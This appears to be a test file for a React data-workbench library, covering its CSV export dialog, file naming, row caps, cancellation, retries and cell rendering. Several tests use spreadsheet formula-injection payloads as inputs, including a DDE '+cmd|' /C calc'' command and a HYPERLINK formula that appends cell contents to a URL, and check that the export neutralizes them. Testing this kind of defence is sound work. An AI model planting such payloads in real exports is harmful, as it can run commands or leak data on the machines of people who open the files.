/*
 * Copyright [2021-present] [ahoo wang <ahoowang@qq.com> (https://github.com/Ahoo-Wang)].
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *      http://www.apache.org/licenses/LICENSE-2.0
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

import {
  act,
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
  within,
} from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { PagedList } from '@ahoo-wang/wow-client/dsl';
import {
  DEFAULT_RUNTIME_LIMITS,
  MemoryViewStore,
  ViewEngine,
  type DataViewDefinition,
  type OptionSource,
  type RecordData,
  type RuntimeLimits,
  type ViewSource,
} from '../src/index.js';
import { memorySource } from '../src/testing/index.js';
import { DataWorkbench, ViewHost } from '../src/ui/index.js';
import {
  ordersDefinition,
  recordConfig,
  testSource,
  resourcesOf,
} from './fixtures.js';
import {
  dealsKanban,
  LANE_TOTALS,
  pagedDealsDefinition,
} from './fixtures/kanban.js';
import { mine, setup } from './fixtures/ui.js';

afterEach(() => {
  cleanup();
  vi.useRealTimers();
});

/**
 * The whole chain of an export, from the window to the blob: what it says it
 * will hand over, the reading each cell has, the serializer, the file name
 * and what the browser is finally given.
 *
 * The window's own controls against a stubbed controller are
 * `test/resultToolbar.test.tsx`, the scopes and the outcome are
 * `test/useRecordExport.test.tsx` and the fetching is
 * `test/exportRows.test.ts`; this is the one place all of them are the same
 * export (D14).
 */
describe('DataWorkbench export', () => {
  /** The browser's half, which jsdom has none of. */
  function stubObjectUrls() {
    const createObjectURL = vi.fn(() => 'blob:orders');
    const revokeObjectURL = vi.fn();
    Object.assign(URL, { createObjectURL, revokeObjectURL });
    return { createObjectURL, revokeObjectURL };
  }

  /** One workbench over this source, with the ceiling a test needs. */
  function engineFor(source: ViewSource, limits?: Partial<RuntimeLimits>) {
    return new ViewEngine({
      resources: resourcesOf([ordersDefinition()], () => source),
      store: new MemoryViewStore({ instances: [mine] }),
      ...(limits ? { limits: { ...DEFAULT_RUNTIME_LIMITS, ...limits } } : {}),
    });
  }

  /**
   * A source that answers the view's own first query at once and holds every
   * request after it, which are the export's — a long export, stopped where
   * a test wants it.
   */
  function gatedSource(): { source: ViewSource; held: (() => void)[] } {
    const held: (() => void)[] = [];
    let opened = false;
    const answer = { total: 40, exact: true, list: orders(2) };
    return {
      held,
      source: testSource({
        paged: vi.fn((_query, options) => {
          if (!opened) {
            opened = true;
            options?.onFreshness?.('current');
            return Promise.resolve(answer);
          }
          return new Promise<PagedList<RecordData>>(resolve =>
            held.push(() => {
              options?.onFreshness?.('current');
              resolve(answer);
            }),
          );
        }),
      }),
    };
  }

  function orders(count: number): RecordData[] {
    return Array.from({ length: count }, (_row, index) => ({
      id: `o-${index + 1}`,
      warehouse: 'CN',
      amount: (index + 1) * 10,
      status: 'PENDING',
    }));
  }

  /** The window, opened from the one button at the end of the toolbar. */
  async function openWindow() {
    await waitFor(() => expect(screen.getAllByRole('row')).toHaveLength(3));
    fireEvent.click(screen.getByRole('button', { name: 'Export' }));
    return await screen.findByRole('dialog');
  }

  it('says what the file will hold, then hands it over under that name', async () => {
    const { createObjectURL, revokeObjectURL } = stubObjectUrls();
    const onExported = vi.fn();
    const { engine } = setup(testSource());
    render(
      <DataWorkbench
        engine={engine}
        definitionId="orders"
        instanceId="orders-1"
        record={{ onExported: onExported }}
      />,
    );

    const dialog = await openWindow();
    // What is about to happen, before it happens: how many rows, under what
    // conditions, which columns and what the file will be called.
    expect(dialog.textContent).toContain('2 records');
    expect(dialog.textContent).toContain('Conditions: All records');
    expect(dialog.textContent).toContain('2 columns: Order, Amount');
    const named = /File: (Mine-\d{4}-\d{2}-\d{2}\.csv)/.exec(
      dialog.textContent ?? '',
    );
    expect(named).not.toBeNull();

    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));
    const file = onExported.mock.calls[0][0] as {
      name: string;
      text: string;
      rows: number;
      scope: string;
    };
    expect(file.scope).toBe('all');
    expect(file.rows).toBe(2);
    // The name the window promised is the name the browser was given.
    expect(file.name).toBe(named?.[1]);
    // The header is the columns the table draws, by their labels, and every
    // value is the reading the cell above it had.
    expect(file.text).toBe('﻿Order,Amount\r\no-1,10\r\no-2,20\r\n');
    // And it really went to the browser: one blob, made as a CSV, and its
    // URL released again rather than held for the session.
    expect(createObjectURL).toHaveBeenCalledTimes(1);
    expect((createObjectURL.mock.calls[0] as unknown as [Blob])[0].type).toBe(
      'text/csv;charset=utf-8',
    );
    expect(revokeObjectURL).toHaveBeenCalledWith('blob:orders');

    // The same window reports the outcome; nothing is said in the strip
    // above the rows any more.
    await within(dialog).findByText('2 records exported');
    expect(document.querySelector('[data-slot="status-strip"]')).toBeNull();
  });

  it('keeps the promised name when the day turns over under the window', async () => {
    // Only the clock, not the timers: the queries and `waitFor` below run on
    // the real ones, and what this is about is the date the name carries.
    vi.useFakeTimers({ toFake: ['Date'] });
    // Local times rather than UTC, so the day turns over here whatever zone
    // the machine running this is in — `isoDay` reads the same zone.
    vi.setSystemTime(new Date('2026-09-21T23:59:00'));
    const { createObjectURL } = stubObjectUrls();
    const onExported = vi.fn();
    const { engine } = setup(testSource());
    render(
      <DataWorkbench
        engine={engine}
        definitionId="orders"
        instanceId="orders-1"
        record={{ onExported: onExported }}
      />,
    );

    const dialog = await openWindow();
    expect(dialog.textContent).toContain('File: Mine-2026-09-21.csv');

    // A minute and a half of reading what the file will hold, and it is
    // tomorrow. The name was settled when the window opened, so it is still
    // the one on screen — and still the one the browser is handed.
    vi.setSystemTime(new Date('2026-09-22T00:00:30'));
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));
    const file = onExported.mock.calls[0][0] as { name: string };
    expect(file.name).toBe('Mine-2026-09-21.csv');
    expect(createObjectURL).toHaveBeenCalledTimes(1);
    // The outcome names the same file the choice did — one journey, one
    // shell, one promise (D14).
    await within(dialog).findByText('2 records exported');
    expect(dialog.textContent).toContain('File: Mine-2026-09-21.csv');

    // The next opening is a new promise, and it is today's.
    fireEvent.click(
      dialog.querySelector('[data-slot="export-close"]') as HTMLElement,
    );
    await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    fireEvent.click(screen.getByRole('button', { name: 'Export' }));
    const reopened = await screen.findByRole('dialog');
    expect(reopened.textContent).toContain('File: Mine-2026-09-22.csv');
  });

  it('exports the picked rows when that is what was picked', async () => {
    stubObjectUrls();
    const onExported = vi.fn();
    const { engine } = setup(testSource());
    render(
      <DataWorkbench
        engine={engine}
        definitionId="orders"
        instanceId="orders-1"
        record={{ onExported: onExported }}
      />,
    );
    await waitFor(() => expect(screen.getAllByRole('row')).toHaveLength(3));
    fireEvent.click(screen.getByLabelText('Select o-2'));

    const dialog = await openWindow();
    // The picked rows are the default once there are any (D4).
    expect(
      within(dialog)
        .getByRole('radio', { name: 'Selected (1)' })
        .getAttribute('aria-checked'),
    ).toBe('true');
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));
    const file = onExported.mock.calls[0][0] as { text: string; scope: string };
    expect(file.scope).toBe('selected');
    expect(file.text).toBe('﻿Order,Amount\r\no-2,20\r\n');
  });

  it('neutralizes a formula in the file, unless the host turned that off', async () => {
    stubObjectUrls();
    // A value somebody typed, and a negative amount: the one a spreadsheet
    // would evaluate, the other a number it only reads.
    const rows = [{ id: '=HYPERLINK("http://x")', amount: -5 }];
    const exported = async (limits?: Partial<RuntimeLimits>) => {
      const onExported = vi.fn();
      const source = testSource({
        paged: vi.fn(() =>
          Promise.resolve({ total: 1, exact: true, list: rows }),
        ),
      });
      render(
        <DataWorkbench
          engine={engineFor(source, limits)}
          definitionId="orders"
          instanceId="orders-1"
          record={{ onExported }}
        />,
      );
      await waitFor(() => expect(screen.getAllByRole('row')).toHaveLength(2));
      fireEvent.click(screen.getByRole('button', { name: 'Export' }));
      const dialog = await screen.findByRole('dialog');
      fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));
      await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));
      cleanup();
      return (onExported.mock.calls[0][0] as { text: string }).text;
    };

    expect(await exported()).toBe(
      '﻿Order,Amount\r\n"\'=HYPERLINK(""http://x"")",-5\r\n',
    );
    expect(await exported({ exportNeutralizeFormulas: false })).toBe(
      '﻿Order,Amount\r\n"=HYPERLINK(""http://x"")",-5\r\n',
    );
  });

  it('neutralizes formula labels resolved from numeric reference ids (#8455)', async () => {
    stubObjectUrls();
    const base = ordersDefinition();
    const definition: DataViewDefinition = {
      ...base,
      fields: [
        ...base.fields.map(field =>
          field.name === 'amount'
            ? {
                ...field,
                numberFormat: { style: 'currency' as const, currency: 'USD' },
              }
            : field,
        ),
        {
          name: 'customer',
          label: 'Customer',
          kind: 'reference',
          remote: 'customers',
        },
      ],
    };
    const names = new Map<number, string>([
      [42, '=HYPERLINK("https://x/?"&A2,"open")'],
      [43, "+cmd|' /C calc'!A0"],
      [44, '-2+3'],
      [45, '@SUM(A1:A2)'],
      [46, '-$12.00'],
    ]);
    const rows: RecordData[] = [
      { id: 'o-1', customer: 42, amount: -12 },
      { id: 'o-2', customer: 43, amount: -1204.5 },
      { id: 'o-3', customer: 44, amount: 0 },
      { id: 'o-4', customer: 45, amount: 5 },
      { id: 'o-5', customer: 46, amount: 10 },
    ];
    const customers: OptionSource = {
      search: () => Promise.resolve({ items: [], nextCursor: null }),
      resolve: ids =>
        Promise.resolve(
          ids.flatMap(id => {
            const label = typeof id === 'number' ? names.get(id) : undefined;
            return label ? [{ value: id, label }] : [];
          }),
        ),
    };
    const onExported = vi.fn();
    const engine = new ViewEngine({
      resources: resourcesOf([definition], () =>
        testSource({
          paged: vi.fn(() =>
            Promise.resolve({ total: rows.length, exact: true, list: rows }),
          ),
        }),
      ),
      store: new MemoryViewStore({
        instances: [
          {
            ...mine,
            config: recordConfig({
              table: {
                columns: [{ field: 'customer' }, { field: 'amount' }],
              },
            }),
          },
        ],
      }),
      optionSource: () => customers,
    });
    render(
      <DataWorkbench
        engine={engine}
        definitionId="orders"
        instanceId="orders-1"
        record={{ onExported }}
      />,
    );
    await waitFor(() =>
      expect(screen.getAllByRole('row')).toHaveLength(rows.length + 1),
    );
    fireEvent.click(screen.getByRole('button', { name: 'Export' }));
    const dialog = await screen.findByRole('dialog');
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));
    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));

    const file = onExported.mock.calls[0][0] as { text: string };
    expect(file.text).toBe(
      `\uFEFF${[
        'Customer,Amount',
        '"\'=HYPERLINK(""https://x/?""&A2,""open"")",-$12.00',
        "'+cmd|' /C calc'!A0,\"-$1,204.50\"",
        "'-2+3,$0.00",
        "'@SUM(A1:A2),$5.00",
        "'-$12.00,$10.00",
      ].join('\r\n')}\r\n`,
    );
  });

  it('writes a semantic money column as a raw number beside its currency column', async () => {
    stubObjectUrls();
    const base = ordersDefinition();
    const definition: DataViewDefinition = {
      ...base,
      fields: [
        ...base.fields.map(field =>
          field.name === 'amount'
            ? {
                ...field,
                numeric: {
                  type: 'money' as const,
                  scale: 2,
                  currencyField: 'currency',
                },
              }
            : field,
        ),
        { name: 'currency', label: 'Currency', kind: 'string' },
      ],
    };
    const onExported = vi.fn();
    const engine = new ViewEngine({
      resources: resourcesOf([definition], () =>
        testSource({
          paged: vi.fn(() =>
            Promise.resolve({
              total: 1,
              exact: true,
              list: [{ id: 'o-1', amount: -1204.5, currency: 'usd' }],
            }),
          ),
        }),
      ),
      store: new MemoryViewStore({ instances: [mine] }),
    });
    render(
      <DataWorkbench
        engine={engine}
        definitionId="orders"
        instanceId="orders-1"
        record={{ onExported }}
      />,
    );
    await waitFor(() => expect(screen.getAllByRole('row')).toHaveLength(2));
    fireEvent.click(screen.getByRole('button', { name: 'Export' }));
    const dialog = await screen.findByRole('dialog');
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));
    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));

    const file = onExported.mock.calls[0][0] as { text: string };
    expect(file.text).toBe(
      '\uFEFFOrder,Amount,Amount (currency)\r\no-1,-1204.5,USD\r\n',
    );
  });

  it('warns about the ceiling first, and says afterwards what it left out', async () => {
    stubObjectUrls();
    const source = testSource({
      paged: vi.fn(() =>
        Promise.resolve({ total: 10, exact: true, list: orders(5) }),
      ),
    });
    render(
      <DataWorkbench
        engine={engineFor(source, { maxExportRows: 3 })}
        definitionId="orders"
        instanceId="orders-1"
      />,
    );
    await waitFor(() => expect(screen.getAllByRole('row')).toHaveLength(6));
    fireEvent.click(screen.getByRole('button', { name: 'Export' }));
    const dialog = await screen.findByRole('dialog');

    expect(dialog.textContent).toContain(
      'That is more than the 3 one export carries; the file will hold the first 3.',
    );

    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

    await within(dialog).findByText('3 records exported');
    expect(dialog.textContent).toContain(
      'The file holds the first 3 of the 10 records that match.',
    );
  });

  // Before export, a kanban gives no lane's total as the whole; once export
  // runs across every lane, the outcome reports the actual total from the
  // export query rather than a lane's total.
  it.each(LANE_TOTALS)(
    'counts no lane total before export over a kanban, then reports the actual export total: %s',
    async (_name, documents) => {
      stubObjectUrls();
      render(
        <DataWorkbench
          engine={
            new ViewEngine({
              resources: resourcesOf([pagedDealsDefinition()], () =>
                memorySource(documents),
              ),
              store: new MemoryViewStore({ instances: [dealsKanban] }),
              limits: { ...DEFAULT_RUNTIME_LIMITS, maxExportRows: 2 },
            })
          }
          definitionId="deals"
          instanceId={dealsKanban.id}
        />,
      );
      await waitFor(() =>
        expect(
          document.querySelector('[data-slot="record-kanban"]'),
        ).not.toBeNull(),
      );
      fireEvent.click(screen.getByRole('button', { name: 'Export' }));
      const dialog = await screen.findByRole('dialog');
      expect(
        dialog.querySelector('[data-slot="export-rows"]')?.textContent,
      ).toBe('Whatever the current conditions match');

      fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

      await within(dialog).findByText('2 records exported');
      expect(
        dialog.querySelector('[data-slot="export-capped"]')?.textContent,
      ).toBe(
        `The file holds the first 2 of the ${documents.length} records that match.`,
      );
    },
  );

  it('shows the pages coming in, and Escape stops them', async () => {
    stubObjectUrls();
    const onExported = vi.fn();
    const { source, held } = gatedSource();
    render(
      <DataWorkbench
        engine={engineFor(source)}
        definitionId="orders"
        instanceId="orders-1"
        record={{ onExported: onExported }}
      />,
    );
    const dialog = await openWindow();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

    const bar = await within(dialog).findByRole('progressbar', {
      name: 'Exporting',
    });
    expect(bar.getAttribute('aria-valuemax')).toBe('40');
    expect(within(dialog).getByRole('status').textContent).toBe(
      '0 of 40 fetched',
    );

    // Escape is the user's own answer while the pages come in: it stops the
    // run rather than being refused, and the run says nothing about it.
    fireEvent.keyDown(dialog, { key: 'Escape' });
    await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    await act(async () => {
      held[0]?.();
    });
    expect(onExported).not.toHaveBeenCalled();
    expect(document.querySelector('[data-slot="status-strip"]')).toBeNull();
  });

  it('reports a failure in the window, and offers it again', async () => {
    stubObjectUrls();
    const onExported = vi.fn();
    const paged = vi
      .fn()
      .mockResolvedValueOnce({ total: 2, exact: true, list: orders(2) })
      .mockRejectedValueOnce(new Error('gateway down'))
      .mockResolvedValue({ total: 2, exact: true, list: orders(2) });
    render(
      <DataWorkbench
        engine={engineFor(testSource({ paged }))}
        definitionId="orders"
        instanceId="orders-1"
        record={{ onExported: onExported }}
      />,
    );
    const dialog = await openWindow();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

    await within(dialog).findByText('The export failed. gateway down');
    expect(onExported).not.toHaveBeenCalled();

    fireEvent.click(within(dialog).getByRole('button', { name: 'Try again' }));

    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));
    await within(dialog).findByText('2 records exported');
  });

  it('asks again the next time it is opened', async () => {
    stubObjectUrls();
    const { engine } = setup(testSource());
    render(
      <DataWorkbench
        engine={engine}
        definitionId="orders"
        instanceId="orders-1"
      />,
    );
    const dialog = await openWindow();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));
    await within(dialog).findByText('2 records exported');

    fireEvent.click(
      dialog.querySelector('[data-slot="export-close"]') as HTMLElement,
    );
    await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    fireEvent.click(screen.getByRole('button', { name: 'Export' }));

    // A window that reopened on the last outcome would be reporting an
    // export the user has already read.
    const reopened = await screen.findByRole('dialog');
    expect(reopened.textContent).toContain('The result leaves as a CSV file.');
    expect(reopened.textContent).not.toContain('records exported');
  });

  it('notes in the done dialog when records changed while exporting, and omits it when they stood still (#10699)', async () => {
    stubObjectUrls();
    // Stable export: no changed line.
    const stable = setup(testSource());
    render(
      <DataWorkbench
        engine={stable.engine}
        definitionId="orders"
        instanceId="orders-1"
      />,
    );
    const stableDialog = await openWindow();
    fireEvent.click(
      within(stableDialog).getByRole('button', { name: 'Export' }),
    );
    await within(stableDialog).findByText('2 records exported');
    expect(
      stableDialog.querySelector('[data-slot="export-changed"]'),
    ).toBeNull();
    cleanup();

    // Changing export: page 2 shifts so o-2 repeats, giving changed: true.
    let opened = false;
    const all = orders(3);
    const changingSource = testSource({
      paged: vi.fn((query: { pagination?: { index?: number } }) => {
        if (!opened) {
          opened = true;
          return Promise.resolve({
            total: 3,
            exact: true,
            list: all.slice(0, 2),
          });
        }
        const index = query.pagination?.index ?? 1;
        if (index === 1) {
          return Promise.resolve({
            total: 3,
            exact: true,
            list: [all[0]!, all[1]!],
          });
        }
        if (index === 2) {
          return Promise.resolve({
            total: 4,
            exact: true,
            list: [all[1]!, all[2]!],
          });
        }
        return Promise.resolve({ total: 4, exact: true, list: [] });
      }),
    });
    const changingEngine = new ViewEngine({
      resources: resourcesOf(
        [
          ordersDefinition({
            views: [
              {
                id: 'all',
                title: 'All orders',
                config: recordConfig({ pageSize: 2 }),
              },
            ],
          }),
        ],
        () => changingSource,
      ),
      store: new MemoryViewStore({
        instances: [{ ...mine, config: recordConfig({ pageSize: 2 }) }],
      }),
      limits: { ...DEFAULT_RUNTIME_LIMITS, maxPageSize: 2, maxExportRows: 10 },
    });
    render(
      <DataWorkbench
        engine={changingEngine}
        definitionId="orders"
        instanceId="orders-1"
      />,
    );
    const dialog = await openWindow();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));
    await within(dialog).findByText('3 records exported');
    expect(
      dialog.querySelector('[data-slot="export-changed"]')?.textContent,
    ).toBe(
      'The records changed while the file was written, so some may be missing; export again for a whole one.',
    );
  });

  it('uses ViewHost cellRenderers object { render, text } for CSV export with formula neutralization and fallbacks (#11319)', async () => {
    stubObjectUrls();
    const onExported = vi.fn();
    const base = ordersDefinition();
    const definition: DataViewDefinition = {
      ...base,
      id: 'orders.custom-text',
      source: 'orders.custom-text',
      fields: [
        ...base.fields,
        { name: 'reasons', label: 'Reasons', kind: 'array' },
        { name: 'tag', label: 'Tag', kind: 'string' },
        { name: 'note', label: 'Note', kind: 'string' },
      ],
      views: [
        {
          id: 'all',
          title: 'All orders',
          config: recordConfig({
            table: {
              columns: [
                { field: 'id' },
                { field: 'reasons' },
                { field: 'tag' },
                { field: 'note' },
              ],
            },
          }),
        },
      ],
    };
    const rows: RecordData[] = [
      {
        id: 'o-1',
        warehouse: 'CN',
        status: 'PENDING',
        amount: 10,
        reasons: [{ summary: 'Approved by Alice' }],
        tag: 'vip',
        note: 'plain',
      },
      {
        id: 'o-2',
        warehouse: 'US',
        status: 'PENDING',
        amount: 20,
        reasons: [{ summary: '=SUM(A1:A2), risky' }],
        tag: 'fallback',
        note: 'second',
      },
      {
        id: 'o-3',
        warehouse: 'EU',
        status: 'PENDING',
        amount: 30,
        reasons: [],
        tag: 'plus',
        note: 'third',
      },
    ];
    const engine = new ViewEngine({
      resources: [{ definition, source: memorySource(rows) }],
      store: new MemoryViewStore(),
    });
    const textCalls: Array<{ field: string; rowId: unknown }> = [];
    const renderWorkbench = (prefix: string) => (
      <ViewHost
        engine={engine}
        cellRenderers={{
          reasons: {
            render: cell => {
              const items = cell.value as Array<{ summary: string }>;
              if (!Array.isArray(items) || items.length === 0) return null;
              return (
                <span data-slot="custom-reasons">
                  {items.map(item => `${prefix}${item.summary}`).join('; ')}
                </span>
              );
            },
            text: (value, column, row) => {
              textCalls.push({ field: column.field, rowId: row.id });
              const items = value as Array<{ summary: string }>;
              if (!Array.isArray(items) || items.length === 0) return '';
              return items.map(item => `${prefix}${item.summary}`).join('; ');
            },
          },
          tag: {
            render: cell => (
              <span data-slot="custom-tag">{String(cell.value)}</span>
            ),
            text: value => {
              if (value === 'fallback') return undefined;
              if (value === 'plus') return '+cmd|calc';
              return `TAG:${String(value)}`;
            },
          },
          note: cell => (
            <span data-slot="fn-note">{String(cell.value).toUpperCase()}</span>
          ),
        }}
      >
        <DataWorkbench
          definitionId="orders.custom-text"
          record={{ onExported }}
        />
      </ViewHost>
    );

    const { rerender } = render(renderWorkbench(''));
    await waitFor(() =>
      expect(screen.getByText('Approved by Alice')).toBeTruthy(),
    );
    // Plain function renderer and { render, text } object both render on screen.
    expect(screen.getByText('PLAIN')).toBeTruthy();
    expect(screen.queryByText(/items/i)).toBeNull();

    fireEvent.click(screen.getByRole('button', { name: 'Export' }));
    const dialog = await screen.findByRole('dialog');
    fireEvent.click(within(dialog).getByRole('button', { name: 'Export' }));

    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(1));
    const file = onExported.mock.calls[0][0] as { text: string };
    expect(file.text).toBe(
      '\uFEFFOrder,Reasons,Tag,Note\r\n' +
        'o-1,Approved by Alice,TAG:vip,plain\r\n' +
        'o-2,"\'=SUM(A1:A2), risky",fallback,second\r\n' +
        "o-3,,'+cmd|calc,third\r\n",
    );
    expect(textCalls).toEqual([
      { field: 'reasons', rowId: 'o-1' },
      { field: 'reasons', rowId: 'o-2' },
      { field: 'reasons', rowId: 'o-3' },
    ]);

    // Updating cellRenderers updates the exported text without remounting.
    fireEvent.click(
      dialog.querySelector('[data-slot="export-close"]') as HTMLElement,
    );
    await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    rerender(renderWorkbench('[EN] '));
    await waitFor(() =>
      expect(screen.getByText('[EN] Approved by Alice')).toBeTruthy(),
    );

    fireEvent.click(screen.getByRole('button', { name: 'Export' }));
    const updatedDialog = await screen.findByRole('dialog');
    fireEvent.click(
      within(updatedDialog).getByRole('button', { name: 'Export' }),
    );

    await waitFor(() => expect(onExported).toHaveBeenCalledTimes(2));
    const updatedFile = onExported.mock.calls[1][0] as { text: string };
    expect(updatedFile.text).toContain('o-1,[EN] Approved by Alice,');
  });
});
